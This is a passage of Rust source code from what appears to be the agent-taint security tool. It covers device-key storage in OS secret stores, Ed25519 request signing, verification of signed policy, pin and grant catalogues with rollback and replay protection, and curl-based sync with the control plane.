use std::collections::BTreeMap;
use std::fs;
use std::io::{Read, Seek, SeekFrom, Write};
use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use anyhow::{Context, Result, bail};
use base64::Engine;
use base64::engine::general_purpose::STANDARD as B64;
use ed25519_dalek::{Signature, Signer, SigningKey, Verifier, VerifyingKey};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

use crate::audit::audit_log_path;
use crate::discover::discover_local;
use crate::policy::{Policy, save_policy};
use crate::state::{
    ApprovedGrant, clear_session, load_session, lock_session, now_unix, save_session,
    session_file_path,
};

/// Strictly validate an enrolled machine identifier (`1..=128` ASCII `[A-Za-z0-9._-]` chars).
/// Eliminates macOS `/usr/bin/security -i` stdin command injection and `X-Taintd-Machine` header injection.
pub fn validate_machine_id(machine: &str) -> Result<()> {
    if machine.is_empty() || machine.len() > 128 {
        bail!("invalid machine identifier `{machine}` (must be 1..=128 characters)");
    }
    if !machine
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
    {
        bail!(
            "invalid machine identifier `{machine}` (only ASCII [A-Za-z0-9._-] characters are allowed)"
        );
    }
    Ok(())
}

fn random_nonce() -> Result<String> {
    let mut buf = [0u8; 16];
    fs::File::open("/dev/urandom")
        .and_then(|mut f| std::io::Read::read_exact(&mut f, &mut buf))
        .context("reading /dev/urandom for a request nonce")?;
    Ok(buf.iter().map(|b| format!("{b:02x}")).collect())
}

pub(crate) fn write_private_atomic(path: &Path, bytes: &[u8]) -> Result<()> {
    let parent = path
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .unwrap_or_else(|| Path::new("."));
    fs::create_dir_all(parent).with_context(|| format!("creating {}", parent.display()))?;
    let _ = fs::set_permissions(parent, fs::Permissions::from_mode(0o700));

    let base_name = path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("tmp");
    let tmp = parent.join(format!(
        ".{base_name}.{}.{}.tmp",
        std::process::id(),
        random_nonce()?
    ));
    let mut f = fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(&tmp)
        .with_context(|| format!("creating temp file {}", tmp.display()))?;
    if let Err(e) = f.write_all(bytes).and_then(|_| f.flush()) {
        let _ = fs::remove_file(&tmp);
        return Err(e).with_context(|| format!("writing {}", tmp.display()));
    }
    drop(f);
    if let Err(e) = fs::rename(&tmp, path) {
        let _ = fs::remove_file(&tmp);
        return Err(e).with_context(|| format!("renaming {} -> {}", tmp.display(), path.display()));
    }
    Ok(())
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CloudEnrollment {
    pub server: String,
    pub server_pubkey_b64: String,
    pub machine: String,
    pub kind: String,
    pub key_backend: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum KeyBackend {
    MacosKeychain,
    SystemdCreds,
    SecretTool,
    File,
}

impl KeyBackend {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::MacosKeychain => "macos-keychain",
            Self::SystemdCreds => "systemd-creds",
            Self::SecretTool => "secret-tool",
            Self::File => "file",
        }
    }

    pub fn parse(s: &str) -> Result<Self> {
        match s.trim() {
            "macos-keychain" => Ok(Self::MacosKeychain),
            "systemd-creds" => Ok(Self::SystemdCreds),
            "secret-tool" => Ok(Self::SecretTool),
            "file" => Ok(Self::File),
            other => bail!("unsupported key_backend '{other}' in cloud.json"),
        }
    }
}

pub fn config_dir_for_policy(policy_path: &Path) -> PathBuf {
    policy_path
        .parent()
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("."))
}

pub fn cloud_config_path(policy_path: &Path) -> PathBuf {
    config_dir_for_policy(policy_path).join("cloud.json")
}

pub fn device_cred_path(config_dir: &Path) -> PathBuf {
    config_dir.join("device.key.cred")
}

pub fn device_file_key_path(config_dir: &Path) -> PathBuf {
    config_dir.join("device.key")
}

pub fn load_enrollment(policy_path: &Path) -> Result<Option<CloudEnrollment>> {
    let path = cloud_config_path(policy_path);
    if !path.exists() {
        return Ok(None);
    }
    let raw = fs::read_to_string(&path)
        .with_context(|| format!("reading enrollment config {}", path.display()))?;
    let cfg: CloudEnrollment = serde_json::from_str(&raw)
        .with_context(|| format!("parsing enrollment config {}", path.display()))?;
    validate_machine_id(&cfg.machine)?;
    Ok(Some(cfg))
}

fn save_enrollment(policy_path: &Path, cfg: &CloudEnrollment) -> Result<()> {
    validate_machine_id(&cfg.machine)?;
    let path = cloud_config_path(policy_path);
    write_private_atomic(&path, &serde_json::to_vec_pretty(cfg)?)
}

fn sha256_hex(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    let mut out = String::with_capacity(64);
    for b in digest {
        out.push_str(&format!("{b:02x}"));
    }
    out
}

fn generate_ed25519_seed() -> Result<[u8; 32]> {
    let mut f = fs::File::open("/dev/urandom").context("opening /dev/urandom for Ed25519 key")?;
    let mut seed = [0u8; 32];
    f.read_exact(&mut seed)
        .context("reading 32 random bytes from /dev/urandom")?;
    Ok(seed)
}

fn probe_systemd_creds_user() -> bool {
    let Ok(mut child) = Command::new("systemd-creds")
        .args(["encrypt", "--user", "--no-ask-password", "--name=probe", "-", "-"])
        .env("SYSTEMD_ASK_PASSWORD", "0")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
    else {
        return false;
    };
    if let Some(mut stdin) = child.stdin.take() {
        let _ = stdin.write_all(b"ok");
    }
    child
        .wait_with_output()
        .is_ok_and(|o| o.status.success() && !o.stdout.is_empty())
}

pub(crate) fn command_exists(bin: &str) -> bool {
    Command::new("sh")
        .args(["-c", &format!("command -v {bin} >/dev/null 2>&1")])
        .status()
        .is_ok_and(|s| s.success())
}

pub fn detect_key_backend(allow_file_key: bool) -> Result<KeyBackend> {
    if allow_file_key {
        return Ok(KeyBackend::File);
    }
    if cfg!(target_os = "macos") {
        if Path::new("/usr/bin/security").exists() || command_exists("security") {
            return Ok(KeyBackend::MacosKeychain);
        }
        bail!(
            "Prerequisite missing: macOS Keychain CLI (`/usr/bin/security`) not found.\n\
             For headless/CI environments without Keychain access, re-run with `--allow-file-key`."
        );
    }

    if probe_systemd_creds_user() {
        return Ok(KeyBackend::SystemdCreds);
    }
    if command_exists("secret-tool") {
        return Ok(KeyBackend::SecretTool);
    }
    bail!(
        "Prerequisite missing: no OS-native secret store available for the Ed25519 device key.\n\
         Supported secure backends:\n\
         - Linux (recommended): systemd >= 256 user credentials (`systemd-creds encrypt --user`)\n\
         - Linux desktop: libsecret (`secret-tool` / GNOME Keyring / KWallet)\n\
         - macOS: macOS Keychain (`/usr/bin/security`)\n\
         For containers or minimal headless hosts without systemd-creds/keyring, re-run with `--allow-file-key` \
         (stores a 0600 key file protected by agent-taint's credential denylist)."
    );
}

fn keychain_account(machine: &str) -> Result<String> {
    validate_machine_id(machine)?;
    Ok(format!("device-key:{machine}"))
}

fn store_device_seed(
    backend: KeyBackend,
    config_dir: &Path,
    machine: &str,
    seed: &[u8; 32],
) -> Result<()> {
    validate_machine_id(machine)?;
    fs::create_dir_all(config_dir)?;
    let _ = fs::set_permissions(config_dir, fs::Permissions::from_mode(0o700));
    let seed_b64 = B64.encode(seed);

    match backend {
        KeyBackend::MacosKeychain => {
            // Use `security -i` over stdin so the private seed never appears in process argv.
            let account = keychain_account(machine)?;
            let mut child = Command::new("/usr/bin/security")
                .arg("-i")
                .stdin(Stdio::piped())
                .stdout(Stdio::null())
                .stderr(Stdio::piped())
                .spawn()
                .context("executing /usr/bin/security")?;
            if let Some(mut stdin) = child.stdin.take() {
                writeln!(
                    stdin,
                    "add-generic-password -U -s \"agent-taint\" -a \"{account}\" -w \"{seed_b64}\""
                )?;
            }
            let out = child.wait_with_output()?;
            if !out.status.success() {
                bail!(
                    "macOS Keychain store failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
        }
        KeyBackend::SystemdCreds => {
            let dest = device_cred_path(config_dir);
            let mut child = Command::new("systemd-creds")
                .args(["encrypt", "--user", "--no-ask-password", "--name=device_key", "-"])
                .arg(&dest)
                .env("SYSTEMD_ASK_PASSWORD", "0")
                .stdin(Stdio::piped())
                .stdout(Stdio::null())
                .stderr(Stdio::piped())
                .spawn()
                .context("executing systemd-creds encrypt")?;
            if let Some(mut stdin) = child.stdin.take() {
                stdin.write_all(seed_b64.as_bytes())?;
            }
            let out = child.wait_with_output()?;
            if !out.status.success() {
                bail!(
                    "systemd-creds encrypt failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
            let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o600));
        }
        KeyBackend::SecretTool => {
            let account = keychain_account(machine)?;
            let mut child = Command::new("secret-tool")
                .args([
                    "store",
                    "--label=agent-taint device key",
                    "service",
                    "agent-taint",
                    "account",
                    &account,
                ])
                .stdin(Stdio::piped())
                .stdout(Stdio::null())
                .stderr(Stdio::piped())
                .spawn()
                .context("executing secret-tool store")?;
            if let Some(mut stdin) = child.stdin.take() {
                stdin.write_all(seed_b64.as_bytes())?;
            }
            let out = child.wait_with_output()?;
            if !out.status.success() {
                bail!(
                    "secret-tool store failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
        }
        KeyBackend::File => {
            let dest = device_file_key_path(config_dir);
            write_private_atomic(&dest, format!("{seed_b64}\n").as_bytes())
                .with_context(|| format!("writing {}", dest.display()))?;
        }
    }
    Ok(())
}

fn decode_seed_b64(raw: &str) -> Result<SigningKey> {
    let bytes: [u8; 32] = B64
        .decode(raw.trim())
        .context("decoding base64 device key")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("device signing key must be 32 bytes"))?;
    Ok(SigningKey::from_bytes(&bytes))
}

fn load_device_signing_key(
    backend: KeyBackend,
    config_dir: &Path,
    machine: &str,
) -> Result<SigningKey> {
    validate_machine_id(machine)?;
    if let Ok(cred_dir) = std::env::var("CREDENTIALS_DIRECTORY")
        && !cred_dir.is_empty()
    {
        let p = PathBuf::from(cred_dir).join("device_key");
        if p.exists() {
            let raw = fs::read_to_string(&p)
                .with_context(|| format!("reading systemd credential {}", p.display()))?;
            return decode_seed_b64(&raw);
        }
    }

    match backend {
        KeyBackend::MacosKeychain => {
            let account = keychain_account(machine)?;
            let out = Command::new("/usr/bin/security")
                .args(["find-generic-password", "-s", "agent-taint", "-a", &account, "-w"])
                .output()
                .context("executing /usr/bin/security find-generic-password")?;
            if !out.status.success() {
                bail!(
                    "macOS Keychain lookup failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
            decode_seed_b64(&String::from_utf8_lossy(&out.stdout))
        }
        KeyBackend::SystemdCreds => {
            let src = device_cred_path(config_dir);
            let out = Command::new("systemd-creds")
                .args(["decrypt", "--user", "--no-ask-password", "--name=device_key"])
                .arg(&src)
                .arg("-")
                .env("SYSTEMD_ASK_PASSWORD", "0")
                .output()
                .context("executing systemd-creds decrypt")?;
            if !out.status.success() {
                bail!(
                    "systemd-creds decrypt failed for {}: {}",
                    src.display(),
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
            decode_seed_b64(&String::from_utf8_lossy(&out.stdout))
        }
        KeyBackend::SecretTool => {
            let account = keychain_account(machine)?;
            let out = Command::new("secret-tool")
                .args(["lookup", "service", "agent-taint", "account", &account])
                .output()
                .context("executing secret-tool lookup")?;
            if !out.status.success() {
                bail!(
                    "secret-tool lookup failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
            decode_seed_b64(&String::from_utf8_lossy(&out.stdout))
        }
        KeyBackend::File => {
            let src = device_file_key_path(config_dir);
            let raw = fs::read_to_string(&src)
                .with_context(|| format!("reading device key {}", src.display()))?;
            decode_seed_b64(&raw)
        }
    }
}

pub struct DeviceAuth<'a> {
    pub machine: &'a str,
    pub signing_key: &'a SigningKey,
}

// The signed messages are a version tag followed by a JSON array of the fields, so no field can run into the
// next one. agent-taint-cloud builds the same strings in `signing.rs`; change both together.

pub fn sign_device_request(
    sk: &SigningKey,
    method: &str,
    path_and_query: &str,
    timestamp: i64,
    nonce: &str,
    body: &[u8],
) -> String {
    let msg = format!(
        "device:v2:{}",
        json!([
            method.to_ascii_uppercase(),
            path_and_query,
            timestamp,
            nonce,
            sha256_hex(body)
        ])
    );
    B64.encode(sk.sign(msg.as_bytes()).to_bytes())
}

fn query_escape(value: &str) -> String {
    let mut out = String::with_capacity(value.len());
    for b in value.bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~') {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

/// A file only this user can read, holding one request header, removed when dropped. curl reads the header
/// from it (`-H @file`), so a bearer token is never on a command line other local users can list.
struct HeaderFile(PathBuf);

impl HeaderFile {
    fn create(header_line: &str) -> Result<Self> {
        let dir = std::env::var_os("XDG_RUNTIME_DIR")
            .map(PathBuf::from)
            .filter(|d| d.is_absolute() && d.is_dir())
            .unwrap_or_else(std::env::temp_dir);
        let path = dir.join(format!(
            ".agent-taint-hdr-{}-{}",
            std::process::id(),
            random_nonce()?
        ));
        let mut file = fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o600)
            .open(&path)
            .with_context(|| format!("creating {}", path.display()))?;
        let guard = Self(path);
        writeln!(file, "{header_line}")?;
        Ok(guard)
    }
}

impl Drop for HeaderFile {
    fn drop(&mut self) {
        let _ = fs::remove_file(&self.0);
    }
}

fn default_profile() -> String {
    "default".to_string()
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SignedPolicyEnvelope {
    #[serde(default = "default_profile")]
    pub profile: String,
    pub version: i64,
    pub updated_at: String,
    pub policy: Value,
    pub signature_b64: String,
}

#[derive(Debug, Deserialize)]
pub struct SignedMcpPinsResponse {
    pub version: i64,
    #[serde(default)]
    #[allow(dead_code)]
    pub pins: Vec<Value>,
    pub pin_map: Value,
    pub updated_at: String,
    pub signature_b64: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SignedGatePinsResponse {
    pub version: i64,
    pub updated_at: String,
    pub pins: Value,
    #[serde(default)]
    pub server_pubkey_b64: String,
    pub signature_b64: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PersistedOrgGatePins {
    pub version: i64,
    pub updated_at: String,
    pub pins: BTreeMap<String, String>,
    pub server_pubkey_b64: String,
    pub signature_b64: String,
}

pub fn verify_signed_mcp_pins(
    public_key_b64: &str,
    version: i64,
    updated_at: &str,
    payload_json: &str,
    signature_b64: &str,
) -> Result<bool> {
    if version < 1 {
        return Ok(false);
    }
    let pk_bytes: [u8; 32] = B64
        .decode(public_key_b64.trim())
        .context("decoding base64 public key")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 public key must be 32 bytes"))?;
    let sig_bytes: [u8; 64] = B64
        .decode(signature_b64.trim())
        .context("decoding base64 signature")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 signature must be 64 bytes"))?;
    let vk = VerifyingKey::from_bytes(&pk_bytes).context("invalid Ed25519 public key")?;
    let sig = Signature::from_bytes(&sig_bytes);
    let msg = format!(
        "mcp-pins:v1:{}",
        json!([version, updated_at, payload_json])
    );
    Ok(vk.verify(msg.as_bytes(), &sig).is_ok())
}

pub fn verify_and_extract_mcp_pins(
    public_key_b64: &str,
    resp: &SignedMcpPinsResponse,
) -> Result<BTreeMap<String, String>> {
    let payload_json =
        serde_json::to_string(&resp.pin_map).context("serializing canonical pin_map payload")?;
    let ok = verify_signed_mcp_pins(
        public_key_b64,
        resp.version,
        &resp.updated_at,
        &payload_json,
        &resp.signature_b64,
    )?;
    if !ok {
        bail!(
            "REFUSED: Ed25519 signature verification failed for /api/v1/mcp-pins catalog against pinned public key"
        );
    }
    let obj = resp
        .pin_map
        .as_object()
        .context("invalid /api/v1/mcp-pins response: pin_map is not a JSON object")?;
    let mut out = BTreeMap::new();
    for (k, v) in obj {
        let Some((srv, tool)) = k.split_once("::") else {
            bail!("invalid pin_key `{k}` in /api/v1/mcp-pins (expected `server::tool`)");
        };
        if srv.is_empty() || srv.contains(':') || tool.is_empty() {
            bail!("invalid pin_key `{k}` in /api/v1/mcp-pins");
        }
        let sha = v
            .as_str()
            .with_context(|| format!("invalid sha256 value for pin `{k}`"))?;
        if sha.len() != 64 || !sha.bytes().all(|b| b.is_ascii_hexdigit()) {
            bail!("invalid sha256 hex digest for pin `{k}`");
        }
        out.insert(k.clone(), sha.to_ascii_lowercase());
    }
    Ok(out)
}

#[derive(Debug, Serialize, Deserialize)]
struct OrgMcpPinsMeta {
    version: i64,
    updated_at: String,
}

pub fn org_mcp_pins_meta_path(state_dir: &Path) -> PathBuf {
    state_dir.join(".org-mcp-pins.meta.json")
}

pub fn apply_verified_org_mcp_pins(
    state_dir: &Path,
    public_key_b64: &str,
    resp: &SignedMcpPinsResponse,
    dry_run: bool,
) -> Result<BTreeMap<String, String>> {
    let pins = verify_and_extract_mcp_pins(public_key_b64, resp)?;
    let meta_path = org_mcp_pins_meta_path(state_dir);
    if meta_path.exists() {
        let raw = fs::read(&meta_path).with_context(|| {
            format!(
                "reading MCP pin version sidecar {} (failing closed)",
                meta_path.display()
            )
        })?;
        let prev: OrgMcpPinsMeta = serde_json::from_slice(&raw).with_context(|| {
            format!(
                "corrupt MCP pin version sidecar {} (refusing potential rollback)",
                meta_path.display()
            )
        })?;
        if resp.version < prev.version {
            bail!(
                "REFUSED: /api/v1/mcp-pins catalog v{} is older than v{} already applied (rollback)",
                resp.version,
                prev.version
            );
        }
    }

    if !dry_run {
        let org_pin_path = crate::mcp_proxy::default_org_pin_file(state_dir);
        let store = crate::mcp_proxy::McpPinStore { pins: pins.clone() };
        let store_bytes = serde_json::to_vec_pretty(&store)?;
        write_private_atomic(&org_pin_path, &store_bytes)?;
        let meta = OrgMcpPinsMeta {
            version: resp.version,
            updated_at: resp.updated_at.clone(),
        };
        write_private_atomic(&meta_path, &serde_json::to_vec(&meta)?)?;
    }
    Ok(pins)
}

pub fn verify_signed_gate_pins(
    public_key_b64: &str,
    version: i64,
    updated_at: &str,
    payload_json: &str,
    signature_b64: &str,
) -> Result<bool> {
    if version < 1 {
        return Ok(false);
    }
    let pk_bytes: [u8; 32] = B64
        .decode(public_key_b64.trim())
        .context("decoding base64 public key")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 public key must be 32 bytes"))?;
    let sig_bytes: [u8; 64] = B64
        .decode(signature_b64.trim())
        .context("decoding base64 signature")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 signature must be 64 bytes"))?;
    let vk = VerifyingKey::from_bytes(&pk_bytes).context("invalid Ed25519 public key")?;
    let sig = Signature::from_bytes(&sig_bytes);
    let msg = format!(
        "gate-pins:v1:{}",
        json!([version, updated_at, payload_json])
    );
    Ok(vk.verify(msg.as_bytes(), &sig).is_ok())
}

pub fn verify_and_extract_gate_pins(
    public_key_b64: &str,
    resp: &SignedGatePinsResponse,
) -> Result<BTreeMap<String, String>> {
    let payload_json =
        serde_json::to_string(&resp.pins).context("serializing canonical gate pins payload")?;
    let ok = verify_signed_gate_pins(
        public_key_b64,
        resp.version,
        &resp.updated_at,
        &payload_json,
        &resp.signature_b64,
    )?;
    if !ok {
        bail!(
            "REFUSED: Ed25519 signature verification failed for /api/v1/gate-pins catalog against pinned public key"
        );
    }
    let obj = resp
        .pins
        .as_object()
        .context("invalid /api/v1/gate-pins response: pins is not a JSON object")?;
    let mut out = BTreeMap::new();
    for (k, v) in obj {
        let Some((scope, path)) = k.split_once("::") else {
            bail!("invalid gate pin key `{k}` in /api/v1/gate-pins (expected `scope::path`)");
        };
        if scope.is_empty()
            || scope.contains("::")
            || path.is_empty()
            || scope.chars().any(char::is_control)
            || path.chars().any(char::is_control)
        {
            bail!("invalid gate pin key `{k}` in /api/v1/gate-pins");
        }
        let hash = v
            .as_str()
            .with_context(|| format!("invalid hash_hex value for gate pin `{k}`"))?;
        if hash.len() != 64 || !hash.bytes().all(|b| b.is_ascii_hexdigit()) {
            bail!("invalid 64-char hex digest for gate pin `{k}`");
        }
        out.insert(k.clone(), hash.to_ascii_lowercase());
    }
    Ok(out)
}

#[derive(Debug, Serialize, Deserialize)]
struct OrgGatePinsMeta {
    version: i64,
    updated_at: String,
}

pub fn default_agent_gate_dir() -> Result<PathBuf> {
    let home = crate::state::trusted_home_dir()?;
    let cwd = std::env::current_dir().ok();
    Ok(crate::state::trusted_config_subdir(
        &home,
        cwd.as_deref(),
        "agent-gate",
    ))
}

pub fn org_gate_pins_file_path(gate_dir: &Path) -> PathBuf {
    gate_dir.join("org-pins.json")
}

pub fn org_gate_pins_meta_path(gate_dir: &Path) -> PathBuf {
    gate_dir.join(".org-gate-pins.meta.json")
}

pub fn apply_verified_org_gate_pins(
    gate_dir: &Path,
    public_key_b64: &str,
    resp: &SignedGatePinsResponse,
    dry_run: bool,
) -> Result<BTreeMap<String, String>> {
    let pins = verify_and_extract_gate_pins(public_key_b64, resp)?;
    let meta_path = org_gate_pins_meta_path(gate_dir);
    if meta_path.exists() {
        let raw = fs::read(&meta_path).with_context(|| {
            format!(
                "reading gate pin version sidecar {} (failing closed)",
                meta_path.display()
            )
        })?;
        let prev: OrgGatePinsMeta = serde_json::from_slice(&raw).with_context(|| {
            format!(
                "corrupt gate pin version sidecar {} (refusing potential rollback)",
                meta_path.display()
            )
        })?;
        if resp.version < prev.version {
            bail!(
                "REFUSED: /api/v1/gate-pins catalog v{} is older than v{} already applied (rollback)",
                resp.version,
                prev.version
            );
        }
    }

    if !dry_run {
        let org_pin_path = org_gate_pins_file_path(gate_dir);
        let envelope = PersistedOrgGatePins {
            version: resp.version,
            updated_at: resp.updated_at.clone(),
            pins: pins.clone(),
            server_pubkey_b64: public_key_b64.trim().to_string(),
            signature_b64: resp.signature_b64.trim().to_string(),
        };
        write_private_atomic(&org_pin_path, &serde_json::to_vec_pretty(&envelope)?)?;
        let meta = OrgGatePinsMeta {
            version: resp.version,
            updated_at: resp.updated_at.clone(),
        };
        write_private_atomic(&meta_path, &serde_json::to_vec(&meta)?)?;
    }
    Ok(pins)
}

pub fn verify_signed_policy(
    public_key_b64: &str,
    profile: &str,
    version: i64,
    updated_at: &str,
    canonical_policy_json: &str,
    signature_b64: &str,
) -> Result<bool> {
    let pk_bytes: [u8; 32] = B64
        .decode(public_key_b64.trim())
        .context("decoding base64 public key")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 public key must be 32 bytes"))?;
    let sig_bytes: [u8; 64] = B64
        .decode(signature_b64.trim())
        .context("decoding base64 signature")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 signature must be 64 bytes"))?;
    let vk = VerifyingKey::from_bytes(&pk_bytes).context("invalid Ed25519 public key")?;
    let sig = Signature::from_bytes(&sig_bytes);
    let msg = format!(
        "policy:v2:{}",
        json!([profile, version, updated_at, canonical_policy_json])
    );
    Ok(vk.verify(msg.as_bytes(), &sig).is_ok())
}

fn curl_request(
    method: &str,
    base: &str,
    url: &str,
    token: Option<&str>,
    device_auth: Option<&DeviceAuth<'_>>,
    body: Option<&str>,
) -> Result<String> {
    if !(url.starts_with("https://") || url.starts_with("http://"))
        || url.chars().any(|c| c.is_control() || c.is_whitespace())
    {
        bail!("invalid control-plane URL `{url}`");
    }
    let path_and_query = url
        .strip_prefix(base)
        .filter(|rest| rest.starts_with('/'))
        .with_context(|| format!("request URL {url} is not under {base}"))?;
    let mut token_header: Option<HeaderFile> = None;
    let mut cmd = Command::new("curl");
    cmd.arg("-sS")
        .arg("--fail-with-body")
        .arg("--max-time")
        .arg("15")
        .arg("-X")
        .arg(method);

    if let Some(dev) = device_auth {
        validate_machine_id(dev.machine)?;
        let ts = now_unix() as i64;
        let body_bytes = body.map(|s| s.as_bytes()).unwrap_or(&[]);
        let nonce = random_nonce()?;
        let sig = sign_device_request(
            dev.signing_key,
            method,
            path_and_query,
            ts,
            &nonce,
            body_bytes,
        );
        // Not secrets: each signature is good for this one request, once.
        cmd.arg("-H")
            .arg(format!("X-Taintd-Machine: {}", dev.machine))
            .arg("-H")
            .arg(format!("X-Taintd-Timestamp: {ts}"))
            .arg("-H")
            .arg(format!("X-Taintd-Nonce: {nonce}"))
            .arg("-H")
            .arg(format!("X-Taintd-Signature: {sig}"));
    } else if let Some(tok) = token
        && !tok.is_empty()
    {
        if tok.contains(['\n', '\r']) {
            bail!("bearer token must be a single line");
        }
        let file = HeaderFile::create(&format!("Authorization: Bearer {tok}"))?;
        cmd.arg("-H").arg(format!("@{}", file.0.display()));
        token_header = Some(file);
    }
    if body.is_some() {
        cmd.arg("-H")
            .arg("Content-Type: application/json")
            .arg("--data-binary")
            .arg("@-");
        cmd.stdin(Stdio::piped());
    }
    cmd.arg("--").arg(url);
    cmd.stdout(Stdio::piped()).stderr(Stdio::piped());

    let mut child = cmd
        .spawn()
        .context("failed to execute `curl` (required for `agent-taint sync`)")?;
    if let Some(payload) = body
        && let Some(mut stdin) = child.stdin.take()
    {
        stdin.write_all(payload.as_bytes())?;
    }
    let out = child.wait_with_output()?;
    drop(token_header);
    if !out.status.success() {
        let stderr = String::from_utf8_lossy(&out.stderr);
        let stdout = String::from_utf8_lossy(&out.stdout);
        let detail = format_curl_failure_detail(stderr.trim(), stdout.trim());
        bail!(
            "sync request {method} {url} failed ({}): {detail}",
            out.status
        );
    }
    Ok(String::from_utf8_lossy(&out.stdout).to_string())
}

pub(crate) fn format_curl_failure_detail(stderr: &str, stdout: &str) -> String {
    match (stderr.is_empty(), stdout.is_empty()) {
        (false, false) => format!("{stderr} — response body: {stdout}"),
        (false, true) => stderr.to_string(),
        (true, false) => format!("response body: {stdout}"),
        (true, true) => "HTTP request failed with no response body".to_string(),
    }
}

#[derive(Debug, Clone, Deserialize)]
pub struct RemoteGrant {
    pub id: i64,
    #[serde(default)]
    pub machine: String,
    pub session_id: String,
    pub kind: String,
    #[serde(default)]
    pub tool: String,
    pub rule: String,
    #[serde(default)]
    pub target: String,
    pub status: String,
    pub exp_unix: Option<i64>,
    pub nonce: Option<String>,
    pub signature_b64: Option<String>,
}

pub fn verify_signed_grant(
    public_key_b64: &str,
    grant: &RemoteGrant,
    now_secs: u64,
) -> Result<bool> {
    if grant.status != "approved" {
        return Ok(false);
    }
    let (Some(exp_unix), Some(nonce), Some(sig_b64)) = (
        grant.exp_unix,
        grant.nonce.as_deref(),
        grant.signature_b64.as_deref(),
    ) else {
        return Ok(false);
    };
    if nonce.trim().is_empty() || exp_unix <= 0 || (exp_unix as u64) <= now_secs {
        return Ok(false);
    }
    let pk_bytes: [u8; 32] = B64
        .decode(public_key_b64.trim())
        .context("decoding base64 public key")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 public key must be 32 bytes"))?;
    let sig_bytes: [u8; 64] = B64
        .decode(sig_b64.trim())
        .context("decoding base64 grant signature")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 signature must be 64 bytes"))?;
    let vk = VerifyingKey::from_bytes(&pk_bytes).context("invalid Ed25519 public key")?;
    let sig = Signature::from_bytes(&sig_bytes);
    let msg = format!(
        "grant:v2:{}",
        json!([
            grant.id,
            grant.machine,
            grant.session_id,
            grant.kind,
            grant.tool,
            grant.rule,
            grant.target,
            exp_unix,
            nonce
        ])
    );
    Ok(vk.verify(msg.as_bytes(), &sig).is_ok())
}

fn used_grants_path(state_dir: &Path) -> PathBuf {
    state_dir
        .parent()
        .map(|p| p.join("used_grants.json"))
        .unwrap_or_else(|| state_dir.join("used_grants.json"))
}

fn lock_used_grants(state_dir: &Path) -> Result<fs::File> {
    let ug_path = used_grants_path(state_dir);
    let parent = ug_path
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .unwrap_or(state_dir);
    fs::create_dir_all(parent).with_context(|| format!("creating {}", parent.display()))?;
    let _ = fs::set_permissions(parent, fs::Permissions::from_mode(0o700));
    let lock_path = parent.join(".used_grants.lock");
    let file = fs::OpenOptions::new()
        .create(true)
        .read(true)
        .write(true)
        .truncate(false)
        .mode(0o600)
        .open(&lock_path)
        .with_context(|| format!("opening {}", lock_path.display()))?;
    file.lock()
        .with_context(|| format!("locking {}", lock_path.display()))?;
    Ok(file)
}

#[derive(Deserialize)]
#[serde(untagged)]
enum UsedGrantsDisk {
    Map(BTreeMap<String, u64>),
    LegacyList(Vec<String>),
}

fn load_used_nonces(state_dir: &Path, now_secs: u64) -> Result<BTreeMap<String, u64>> {
    let path = used_grants_path(state_dir);
    let bytes = match fs::read(&path) {
        Ok(b) => b,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(BTreeMap::new()),
        Err(e) => {
            return Err(e).with_context(|| {
                format!(
                    "reading {} (failing closed on unreadable grant replay ledger)",
                    path.display()
                )
            });
        }
    };
    let parsed: UsedGrantsDisk = serde_json::from_slice(&bytes).with_context(|| {
        format!(
            "corrupt JSON in {} (failing closed to prevent grant replay)",
            path.display()
        )
    })?;
    let mut map = match parsed {
        UsedGrantsDisk::Map(m) => m,
        UsedGrantsDisk::LegacyList(list) => {
            let legacy_exp = now_secs.saturating_add(86_400);
            list.into_iter()
                .filter(|n| !n.trim().is_empty())
                .map(|n| (n, legacy_exp))
                .collect()
        }
    };
    map.retain(|k, exp| !k.trim().is_empty() && *exp > now_secs);
    Ok(map)
}

fn save_used_nonces(state_dir: &Path, nonces: &BTreeMap<String, u64>) -> Result<()> {
    let path = used_grants_path(state_dir);
    write_private_atomic(&path, &serde_json::to_vec_pretty(nonces)?)
}

pub fn apply_verified_grant(
    state_dir: &Path,
    public_key_b64: &str,
    machine: &str,
